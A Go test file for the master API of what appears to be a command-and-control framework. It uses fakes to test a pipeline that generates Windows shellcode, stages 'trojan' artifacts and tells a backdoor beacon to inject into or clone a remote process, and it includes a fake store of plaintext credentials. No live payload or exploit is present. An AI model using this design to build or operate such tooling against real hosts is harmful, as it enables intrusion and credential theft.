package api

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/internal/fileworker/storage"
	"xuantong/internal/master/registry"
	"xuantong/pkg/model"
	pb "xuantong/sdk/proto"
	pbrpc "xuantong/sdk/rpc"
)

// injectFakeFile 是文件节点的假实现：记录凭据申请、对象确认与删除请求。
type injectFakeFile struct {
	pb.UnimplementedFileWorkerServiceServer

	mu       sync.Mutex
	grants   []*pb.GrantTransferReq
	statReq  *pb.StatObjectReq
	statOK   bool
	statSize int64
	deletes  []*pb.DeleteObjectReq
	pullFail bool
	// credStore 是凭据本条目（id → 明文），credKinds 是对应类型（缺省 pw）。
	credStore map[string]string
	credKinds map[string]string
	// credGet 记录最近一次凭据读取请求（供编排用例断言解析来源）。
	credGet *pb.GetCredentialReq
}

func (f *injectFakeFile) GrantTransfer(_ context.Context, req *pb.GrantTransferReq) (*pb.GrantTransferRsp, error) {
	f.mu.Lock()
	f.grants = append(f.grants, req)
	fail := f.pullFail && req.GetDirection() == pb.TransferDirection_TRANSFER_PULL
	f.mu.Unlock()
	if fail {
		return &pb.GrantTransferRsp{Ok: false, Message: "授权表已满"}, nil
	}
	return &pb.GrantTransferRsp{Ok: true, Credential: "TOKEN", BeaconAddr: "9.9.9.9:27003"}, nil
}

func (f *injectFakeFile) StatObject(_ context.Context, req *pb.StatObjectReq) (*pb.ObjectInfoMsg, error) {
	f.mu.Lock()
	f.statReq = req
	ok, size := f.statOK, f.statSize
	f.mu.Unlock()
	if !ok {
		return &pb.ObjectInfoMsg{Ok: false, Message: "对象不存在"}, nil
	}
	return &pb.ObjectInfoMsg{Ok: true, Bucket: req.Bucket, Key: req.Key, Size: size}, nil
}

func (f *injectFakeFile) DeleteObject(_ context.Context, req *pb.DeleteObjectReq) (*pb.Ack, error) {
	f.mu.Lock()
	f.deletes = append(f.deletes, req)
	f.mu.Unlock()
	return &pb.Ack{Ok: true}, nil
}

// deleteReqs 返回已记录的删除请求副本。
func (f *injectFakeFile) deleteReqs() []*pb.DeleteObjectReq {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]*pb.DeleteObjectReq(nil), f.deletes...)
}

// grantReqs 返回已记录的凭据申请副本。
func (f *injectFakeFile) grantReqs() []*pb.GrantTransferReq {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]*pb.GrantTransferReq(nil), f.grants...)
}

// findGrant 返回第一条方向与分区匹配的凭据申请。
func (f *injectFakeFile) findGrant(dir pb.TransferDirection, bucket string) *pb.GrantTransferReq {
	for _, g := range f.grantReqs() {
		if g.GetDirection() == dir && g.GetBucket() == bucket {
			return g
		}
	}
	return nil
}

// GetCredential 返回凭据明文（凭据本可选能力）：凭据表按 id 取口令。
func (f *injectFakeFile) GetCredential(_ context.Context, req *pb.GetCredentialReq) (*pb.CredentialSecretRsp, error) {
	f.mu.Lock()
	f.credGet = req
	secret, ok := f.credStore[req.GetId()]
	kind := f.credKinds[req.GetId()]
	f.mu.Unlock()
	if !ok {
		return &pb.CredentialSecretRsp{Ok: false, Message: "凭据不存在"}, nil
	}
	if kind == "" {
		kind = "pw"
	}
	return &pb.CredentialSecretRsp{Ok: true, Username: "dom\\ops", Kind: kind, Secret: secret}, nil
}

// ListCredentials 列举凭据元数据（凭据本可选能力）。
func (f *injectFakeFile) ListCredentials(_ context.Context, _ *pb.ListCredentialsReq) (*pb.CredentialList, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	out := &pb.CredentialList{}
	for id := range f.credStore {
		kind := f.credKinds[id]
		if kind == "" {
			kind = "pw"
		}
		out.Creds = append(out.Creds, &pb.CredentialMsg{Id: id, Username: "dom\\ops", Kind: kind})
	}
	return out, nil
}

// injectFakeListener 是监听器节点的假实现：额外支持载荷生成。
type injectFakeListener struct {
	*addFakeHTTP

	mu     sync.Mutex
	genReq *pb.GeneratePayloadReq
	genRsp *pb.GeneratePayloadRsp
}

func (f *injectFakeListener) GeneratePayload(_ context.Context, req *pb.GeneratePayloadReq) (*pb.GeneratePayloadRsp, error) {
	f.mu.Lock()
	f.genReq = req
	rsp := f.genRsp
	f.mu.Unlock()
	if rsp != nil {
		return rsp, nil
	}
	return &pb.GeneratePayloadRsp{
		Ok: true, ArtifactRole: "windows", Sha256: "abc123",
		SizeBytes: 123, Filename: "shellcode.hex",
		ShellcodeObjectKey: "vb-inject-test",
	}, nil
}

func (f *injectFakeListener) generateReq() *pb.GeneratePayloadReq {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.genReq
}

func startInjectFileServer(t *testing.T, fake pb.FileWorkerServiceServer) string {
	t.Helper()
	lis, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("监听失败：%v", err)
	}
	srv := pbrpc.NewServer(apiTestKey)
	pb.RegisterFileWorkerServiceServer(srv, fake)
	go func() { _ = srv.Serve(lis) }()
	t.Cleanup(func() {
		srv.Stop()
		_ = lis.Close()
	})
	return lis.Addr().String()
}

func startInjectListenerServer(t *testing.T, fake pb.ListenerWorkerServiceServer) string {
	t.Helper()
	lis, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("监听失败：%v", err)
	}
	srv := pbrpc.NewServer(apiTestKey)
	pb.RegisterListenerWorkerServiceServer(srv, fake)
	go func() { _ = srv.Serve(lis) }()
	t.Cleanup(func() {
		srv.Stop()
		_ = lis.Close()
	})
	return lis.Addr().String()
}

func windowsHost() *pb.HostInfoMsg {
	return &pb.HostInfoMsg{
		Id: "host-1", OsType: "windows", Cpu: "amd64",
		Online: true, SleepTime: "300", Caps: "proc_inject_v1,proc_clone_v1,file_cred_v1,file_proto_v2",
	}
}

// injectFileMeta 是假文件节点的元数据：能力声明要与真实的新版文件节点一致
// （凭据握手 + 文件面协议 v2），否则 master 会按能力门禁拒绝注入。
const injectFileMeta = `{"public_addr_beacon":"9.9.9.9:27003","routes":["/c2/r0","/c2/r1","/c2/r2","/c2/hpull","/c2/r4","/c2/stage","/c2/r6"],"features":["cred_handshake_v1","fs_proto_v2","cred_store_v1"]}`

// setupInjectTest 装配 master + 假监听器 + 假文件节点。
func setupInjectTest(t *testing.T, host *pb.HostInfoMsg, fileAddrOverride string) (*Handler, *injectFakeListener, *injectFakeFile) {
	t.Helper()
	h := setupAPITest(t)

	fakeFile := &injectFakeFile{statOK: true, statSize: 123}
	fileAddr := startInjectFileServer(t, fakeFile)
	if fileAddrOverride != "" {
		fileAddr = fileAddrOverride
	}
	if err := h.Registry.AddNode(registry.KindFile, "file-a", fileAddr, apiTestKey,
		injectFileMeta, "", "2.0.0", "file/v1", "", ""); err != nil {
		t.Fatalf("添加文件节点失败：%v", err)
	}

	fakeHTTP := &addFakeHTTP{
		st:       &pb.WorkerStatus{Name: "node-a", Kind: "listener", Spec: "http/v1"},
		hostInfo: host,
	}
	fakeListener := &injectFakeListener{addFakeHTTP: fakeHTTP}
	httpAddr := startInjectListenerServer(t, fakeListener)
	if err := h.Registry.AddNode(registry.KindListener, "node-a", httpAddr, apiTestKey,
		`{"public_addr":"9.9.9.9:27001","routes":["a","b","c","d","e","f"]}`,
		"", "2.0.0", "http/v1", "", ""); err != nil {
		t.Fatalf("添加监听器节点失败：%v", err)
	}
	return h, fakeListener, fakeFile
}

// callInject 以 admin 身份调用注入接口。
func callInject(t *testing.T, h *Handler, id, pid, fileworker string) (int, string) {
	t.Helper()
	return callProcTask(t, h, "/api/v1/c2/inject", h.InjectShellcode, id, pid, fileworker)
}

// callClone 以 admin 身份调用克隆接口。
func callClone(t *testing.T, h *Handler, id, pid, fileworker string) (int, string) {
	t.Helper()
	return callProcTask(t, h, "/api/v1/c2/clone", h.CloneProcess, id, pid, fileworker)
}

// callProcTask 以 admin 身份调用一个进程类 handler，返回业务码与提示。
func callProcTask(t *testing.T, h *Handler, path string, handler gin.HandlerFunc, id, pid, fileworker string) (int, string) {
	t.Helper()
	data, _ := json.Marshal(map[string]string{"id": id, "pid": pid, "fileworker": fileworker})
	w := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(w)
	c.Request = httptest.NewRequest("POST", path, bytes.NewReader(data))
	c.Request.Header.Set("Content-Type", "application/json")
	c.Set("role", "admin")
	c.Set("username", "admin")
	handler(c)
	var resp struct {
		Code    int    `json:"code"`
		Message string `json:"message"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &resp)
	return resp.Code, resp.Message
}

// waitFor 轮询等待条件成立，超时即失败。
func waitFor(t *testing.T, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	t.Fatalf("等待超时：%s", what)
}

// auditRows 返回本次用例写下的执行日志。
func auditRows(t *testing.T, action string) []model.UserOptLog {
	t.Helper()
	var rows []model.UserOptLog
	if err := model.DB.Where("action = ?", action).Find(&rows).Error; err != nil {
		t.Fatalf("读取执行日志失败：%v", err)
	}
	return rows
}

func TestInjectRejectsMissingFileworker(t *testing.T) {
	h, fake, _ := setupInjectTest(t, windowsHost(), "")
	code, msg := callInject(t, h, "host-1", "4321", "")
	if code != 400 || !strings.Contains(msg, "文件管理节点") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("未选文件节点不应下发任务：%v", sent)
	}
}

func TestInjectRejectsIncapableFileNode(t *testing.T) {
	h := setupAPITest(t)
	fakeFile := &injectFakeFile{statOK: true}
	fileAddr := startInjectFileServer(t, fakeFile)
	// 缺少凭据握手能力声明的旧文件节点。
	meta := `{"public_addr_beacon":"9.9.9.9:27003","routes":["/c2/r0","/c2/r1","/c2/r2","/c2/hpull"]}`
	if err := h.Registry.AddNode(registry.KindFile, "file-a", fileAddr, apiTestKey,
		meta, "", "2.0.0", "file/v1", "", ""); err != nil {
		t.Fatalf("添加文件节点失败：%v", err)
	}
	fakeHTTP := &addFakeHTTP{st: &pb.WorkerStatus{Name: "node-a", Kind: "listener", Spec: "http/v1"}, hostInfo: windowsHost()}
	httpAddr := startInjectListenerServer(t, &injectFakeListener{addFakeHTTP: fakeHTTP})
	if err := h.Registry.AddNode(registry.KindListener, "node-a", httpAddr, apiTestKey,
		`{"public_addr":"9.9.9.9:27001","routes":["a","b","c","d","e","f"]}`,
		"", "2.0.0", "http/v1", "", ""); err != nil {
		t.Fatalf("添加监听器节点失败：%v", err)
	}
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 400 || !strings.Contains(msg, "凭据握手") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
}

func TestInjectRejectsUnknownFileNode(t *testing.T) {
	h, _, _ := setupInjectTest(t, windowsHost(), "")
	code, msg := callInject(t, h, "host-1", "4321", "no-such-node")
	if code != 400 || !strings.Contains(msg, "文件管理节点") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
}

// TestInjectAcceptsAsynchronously 断言接口在生成完成前即返回受理结果。
func TestInjectAcceptsAsynchronously(t *testing.T) {
	h, fake, _ := setupInjectTest(t, windowsHost(), "")
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 200 {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if !strings.Contains(msg, "已受理") {
		t.Fatalf("受理提示缺失：%s", msg)
	}
	// 后台编排最终仍要把任务下发出去。
	waitFor(t, "0xB4 下发", func() bool { return len(fake.sentCommands()) > 0 })
}

// TestInjectPipelineGeneratesConfirmsAndDispatches 断言后台编排的完整链路。
func TestInjectPipelineGeneratesConfirmsAndDispatches(t *testing.T) {
	h, fakeListener, fakeFile := setupInjectTest(t, windowsHost(), "")
	err := h.injectPipeline(context.Background(), "host-1", "file-a", "/c2/hpull",
		4321, "0xB4", "admin", "300")
	if err != nil {
		t.Fatalf("编排失败：%v", err)
	}

	// 现场生成：目标是操作员选定的文件节点。
	gen := fakeListener.generateReq()
	if gen == nil {
		t.Fatal("未调用生成")
	}
	if gen.GetFileworker() != "file-a" || gen.GetPayload() != "windows_shellcode" {
		t.Fatalf("生成请求异常：%+v", gen)
	}
	if gen.GetPushGrants().GetTrojanCredential() == "" || gen.GetPushGrants().GetShellcodeCredential() == "" {
		t.Fatalf("生成请求缺推送凭据：%+v", gen.GetPushGrants())
	}

	// 推送凭据：后门产物分区一把、中转分区一把且绑定本次独立 key。
	trojan := fakeFile.findGrant(pb.TransferDirection_TRANSFER_PUSH, "trojan")
	if trojan == nil {
		t.Fatalf("未申请后门产物分区推送凭据：%+v", fakeFile.grantReqs())
	}
	transfer := fakeFile.findGrant(pb.TransferDirection_TRANSFER_PUSH, "temp")
	if transfer == nil {
		t.Fatalf("未申请中转分区推送凭据：%+v", fakeFile.grantReqs())
	}
	if !strings.HasPrefix(transfer.GetObjectKey(), storage.DispatchKeyPrefix) {
		t.Fatalf("中转对象 key 异常：%q", transfer.GetObjectKey())
	}

	// 确认产物存在：按中转分区与本次 key 查询。
	fakeFile.mu.Lock()
	statReq := fakeFile.statReq
	fakeFile.mu.Unlock()
	if statReq == nil || statReq.GetBucket() != "temp" || statReq.GetKey() != transfer.GetObjectKey() {
		t.Fatalf("产物确认请求异常：%+v", statReq)
	}

	// 拉取凭据：绑定同一对象，TTL 按心跳放大。
	pull := fakeFile.findGrant(pb.TransferDirection_TRANSFER_PULL, "temp")
	if pull == nil || pull.GetObjectKey() != transfer.GetObjectKey() {
		t.Fatalf("拉取凭据异常：%+v", pull)
	}
	if pull.GetTtlSeconds() != 900 {
		t.Fatalf("TTL = %d，期望 900", pull.GetTtlSeconds())
	}

	// 下发内容仍是五段。
	sent := fakeListener.sentCommands()
	want := "0xB4|9.9.9.9:27003|/c2/hpull|TOKEN|4321|abc123"
	if len(sent) != 1 || sent[0] != want {
		t.Fatalf("下发内容 = %v，期望 %q", sent, want)
	}
	// 成功下发时中转对象要留给被控端取件，不能提前删掉。
	if deleted := fakeFile.deleteReqs(); len(deleted) != 0 {
		t.Fatalf("成功下发不应删除中转产物：%+v", deleted)
	}
}

// TestInjectPipelineCleansTransferArtifactOnFailure 断言编排失败时回收中转产物：
// temp 桶不登记元数据、也没有其它回收路径，不删就永久占着文件节点磁盘。
//
// 覆盖三个失败点：确认产物、铸发拉取凭据、下发任务。前两个失败时对象已经
// 落到节点上；第三个失败时对象在、但没有人会来取。
func TestInjectPipelineCleansTransferArtifactOnFailure(t *testing.T) {
	cases := []struct {
		name   string
		broken func(*injectFakeListener, *injectFakeFile)
	}{
		{
			name: "确认产物失败",
			broken: func(_ *injectFakeListener, file *injectFakeFile) {
				file.mu.Lock()
				file.statOK = false
				file.mu.Unlock()
			},
		},
		{
			name: "铸发拉取凭据失败",
			broken: func(_ *injectFakeListener, file *injectFakeFile) {
				file.mu.Lock()
				file.pullFail = true
				file.mu.Unlock()
			},
		},
		{
			name: "下发任务失败",
			broken: func(listener *injectFakeListener, _ *injectFakeFile) {
				listener.mu.Lock()
				listener.sendErr = errors.New("节点不可用")
				listener.mu.Unlock()
			},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			h, fakeListener, fakeFile := setupInjectTest(t, windowsHost(), "")
			tc.broken(fakeListener, fakeFile)

			err := h.injectPipeline(context.Background(), "host-1", "file-a", "/c2/hpull",
				4321, "0xB4", "admin", "300")
			if err == nil {
				t.Fatal("编排应失败")
			}

			// 中转产物按本次请求的独立 key 删除，且只删这一个对象。
			transfer := fakeFile.findGrant(pb.TransferDirection_TRANSFER_PUSH, "temp")
			if transfer == nil {
				t.Fatalf("未申请中转分区推送凭据：%+v", fakeFile.grantReqs())
			}
			deleted := fakeFile.deleteReqs()
			if len(deleted) != 1 {
				t.Fatalf("应删除一次中转产物，实际 %d 次：%+v", len(deleted), deleted)
			}
			if deleted[0].GetBucket() != "temp" || deleted[0].GetKey() != transfer.GetObjectKey() {
				t.Fatalf("删除请求异常：%+v，期望 temp/%s", deleted[0], transfer.GetObjectKey())
			}
		})
	}
}

// TestRunInjectPipelineRecoversPanic 断言后台编排的 panic 不会打死 master：
// 裸 goroutine 没有 gin.Recovery() 兜底，panic 必须在编排边界被收敛成一次失败，
// 并照常写终态执行日志。
func TestRunInjectPipelineRecoversPanic(t *testing.T) {
	h, _, _ := setupInjectTest(t, windowsHost(), "")
	// 台账置空会让编排在调用节点时空指针 panic——正是真实代码里最可能出现的
	// 编程错误形态；这里验证它止步于本次编排，不会终止测试进程。
	h.Registry = nil

	h.runInjectPipeline("host-1", "file-a", "/c2/hpull", 4321, "0xB4", "admin", "300")

	rows := auditRows(t, model.AuditActionInjectShellcode)
	if len(rows) == 0 {
		t.Fatal("panic 后未写执行日志")
	}
	last := rows[len(rows)-1]
	if last.Result != "false" {
		t.Fatalf("panic 记录 result = %q", last.Result)
	}
	if !strings.Contains(last.Content, "异常") {
		t.Fatalf("panic 记录缺少可读结论：%s", last.Content)
	}
}

// TestInjectRejectsMissingHostAsBusinessError 断言主机不存在按业务错误（400）返回，
// 与插件链路口径一致：主机被移除是操作员可纠正的输入问题，不是节点故障。
func TestInjectRejectsMissingHostAsBusinessError(t *testing.T) {
	// 监听器节点不认识这台主机：GetHostInfo 回 NOT_FOUND，归属扫描判定「主机不存在」。
	h, fake, _ := setupInjectTest(t, nil, "")
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 400 {
		t.Fatalf("主机不存在应回 400，实际 code=%d message=%s", code, msg)
	}
	if !strings.Contains(msg, "主机不存在") {
		t.Fatalf("提示应说明主机不存在：%s", msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("主机不存在不应下发任务：%v", sent)
	}
}

// TestInjectPipelineFailureIsAuditedWithoutSecrets 断言准备阶段失败被留痕且不含凭据。
func TestInjectPipelineFailureIsAuditedWithoutSecrets(t *testing.T) {
	h, _, fakeFile := setupInjectTest(t, windowsHost(), "")
	fakeFile.mu.Lock()
	fakeFile.statOK = false
	fakeFile.mu.Unlock()

	// 走完整的后台编排包装：审计由它落库。
	h.runInjectPipeline("host-1", "file-a", "/c2/hpull", 4321, "0xB4", "admin", "300")
	rows := auditRows(t, model.AuditActionInjectShellcode)
	if len(rows) == 0 {
		t.Fatal("失败未写执行日志")
	}
	last := rows[len(rows)-1]
	if last.Result != "false" {
		t.Fatalf("失败记录 result = %q", last.Result)
	}
	for _, secret := range []string{"TOKEN", "/c2/hpull", "abc123"} {
		if strings.Contains(last.Content, secret) {
			t.Fatalf("执行日志泄露 %q：%s", secret, last.Content)
		}
	}
	if !strings.Contains(last.Content, "4321") || !strings.Contains(last.Content, "file-a") {
		t.Fatalf("执行日志缺少目标信息：%s", last.Content)
	}
}

func TestInjectRejectsOldBeacon(t *testing.T) {
	host := windowsHost()
	host.Caps = ""
	h, fake, _ := setupInjectTest(t, host, "")
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 400 || !strings.Contains(msg, "后门版本过旧") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("旧后门不应收到任务：%v", sent)
	}
}

func TestInjectRejectsLinux(t *testing.T) {
	host := windowsHost()
	host.OsType = "linux"
	h, fake, _ := setupInjectTest(t, host, "")
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 400 || !strings.Contains(msg, "Windows x64") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("Linux 主机不应收到任务：%v", sent)
	}
}

func TestInjectRejectsOffline(t *testing.T) {
	host := windowsHost()
	host.Online = false
	h, fake, _ := setupInjectTest(t, host, "")
	code, msg := callInject(t, h, "host-1", "4321", "file-a")
	if code != 400 || !strings.Contains(msg, "不在线") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("离线主机不应收到任务：%v", sent)
	}
}

// TestInjectRejectsInvalidPID 断言注入拒绝非法目标 PID（与 0xAA 的口径一致）。
func TestInjectRejectsInvalidPID(t *testing.T) {
	h, fake, _ := setupInjectTest(t, windowsHost(), "")
	for _, pid := range []string{"0", "-1", "abc"} {
		code, msg := callInject(t, h, "host-1", pid, "file-a")
		if code != 400 {
			t.Fatalf("PID %q 应被拒绝：code=%d message=%s", pid, code, msg)
		}
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("非法 PID 不应下发任务：%v", sent)
	}
}

// TestInjectRejectsSelfAndSystemPID 断言后门自身 PID 与 Windows 0/4 被拒绝。
func TestInjectRejectsSelfAndSystemPID(t *testing.T) {
	host := windowsHost()
	host.CurrentProcess = "4321"
	h, fake, _ := setupInjectTest(t, host, "")
	if code, msg := callInject(t, h, "host-1", "4321", "file-a"); code != 400 || !strings.Contains(msg, "自身") {
		t.Fatalf("后门自身 PID 应被拒绝：code=%d message=%s", code, msg)
	}
	if code, msg := callInject(t, h, "host-1", "4", "file-a"); code != 400 || !strings.Contains(msg, "系统进程") {
		t.Fatalf("系统 PID 应被拒绝：code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("被拒绝的 PID 不应下发任务：%v", sent)
	}
}

// TestCloneProcessDispatch 断言克隆走与注入同构的编排：现场生成后下发 0xA3。
func TestCloneProcessDispatch(t *testing.T) {
	h, fakeListener, fakeFile := setupInjectTest(t, windowsHost(), "")
	err := h.injectPipeline(context.Background(), "host-1", "file-a", "/c2/hpull",
		4321, "0xA3", "admin", "300")
	if err != nil {
		t.Fatalf("编排失败：%v", err)
	}
	if fakeListener.generateReq() == nil {
		t.Fatal("克隆未调用生成")
	}
	if fakeFile.findGrant(pb.TransferDirection_TRANSFER_PUSH, "temp") == nil {
		t.Fatalf("克隆未申请中转分区推送凭据：%+v", fakeFile.grantReqs())
	}
	sent := fakeListener.sentCommands()
	want := "0xA3|9.9.9.9:27003|/c2/hpull|TOKEN|4321|abc123"
	if len(sent) != 1 || sent[0] != want {
		t.Fatalf("下发内容 = %v，期望 %q", sent, want)
	}
}

// TestCloneRejectsOldBeacon 断言缺少 proc_clone_v1 的后门被拒绝（fail-closed）。
func TestCloneRejectsOldBeacon(t *testing.T) {
	host := windowsHost()
	host.Caps = "proc_inject_v1"
	h, fake, _ := setupInjectTest(t, host, "")
	code, msg := callClone(t, h, "host-1", "4321", "file-a")
	if code != 400 || !strings.Contains(msg, "后门版本过旧") {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("旧后门不应收到 0xA3：%v", sent)
	}
}

// TestCloneRejectsInvalidPID 断言克隆的模板 PID 同样要过 PID 校验。
func TestCloneRejectsInvalidPID(t *testing.T) {
	h, fake, _ := setupInjectTest(t, windowsHost(), "")
	code, msg := callClone(t, h, "host-1", "0", "file-a")
	if code != 400 {
		t.Fatalf("code=%d message=%s", code, msg)
	}
	if sent := fake.sentCommands(); len(sent) != 0 {
		t.Fatalf("非法 PID 不应下发任务：%v", sent)
	}
}

// TestInjectPullTTLClampedToDispatchLifetime 断言注入取件凭据的有效期不超过
// 1800 秒：分发物在文件节点上 30 分钟即失效，凭据活得比它久就会出现
// 「凭据有效、载荷已清」的错配。
func TestInjectPullTTLClampedToDispatchLifetime(t *testing.T) {
	cases := []struct {
		sleep string
		want  int64
	}{
		{sleep: "300", want: 900},   // 心跳窗口本身已小于上限
		{sleep: "1200", want: 1800}, // 心跳窗口被钳到上限
		{sleep: "3600", want: 1800},
		{sleep: "bad", want: 900},
	}
	for _, tc := range cases {
		if got := injectPullTTL(tc.sleep); got != tc.want {
			t.Fatalf("injectPullTTL(%q) = %d，期望 %d", tc.sleep, got, tc.want)
		}
	}
}

// TestInjectPipelineClampsPullTTL 断言编排实际下发的取件凭据 TTL 已被钳制：
// 慢心跳主机（心跳 1200 秒）的凭据窗口不会超过分发物的寿命。
func TestInjectPipelineClampsPullTTL(t *testing.T) {
	h, _, fakeFile := setupInjectTest(t, windowsHost(), "")
	err := h.injectPipeline(context.Background(), "host-1", "file-a", "/c2/hpull",
		4321, "0xB4", "admin", "1200")
	if err != nil {
		t.Fatalf("编排失败：%v", err)
	}
	pull := fakeFile.findGrant(pb.TransferDirection_TRANSFER_PULL, "temp")
	if pull == nil {
		t.Fatalf("未申请拉取凭据：%+v", fakeFile.grantReqs())
	}
	if pull.GetTtlSeconds() > injectPullTTLMax {
		t.Fatalf("拉取凭据 TTL = %d，超过上限 %d", pull.GetTtlSeconds(), injectPullTTLMax)
	}
}

// TestDiscardInjectArtifactIsIdempotent 断言中转产物的显式清理幂等：
// 分发物可能已被时效清理或容量淘汰（对象已不在），再次删除仍视为成功。
func TestDiscardInjectArtifactIsIdempotent(t *testing.T) {
	h, _, _ := setupInjectTest(t, windowsHost(), "")
	const key = "vb-inject-11111111-2222-3333-4444-555555555555"
	if err := h.discardInjectArtifact("file-a", key); err != nil {
		t.Fatalf("首次清理失败：%v", err)
	}
	// 对象已被清扫或淘汰后再删一次：幂等，不应报错。
	if err := h.discardInjectArtifact("file-a", key); err != nil {
		t.Fatalf("重复清理应视为成功：%v", err)
	}
}
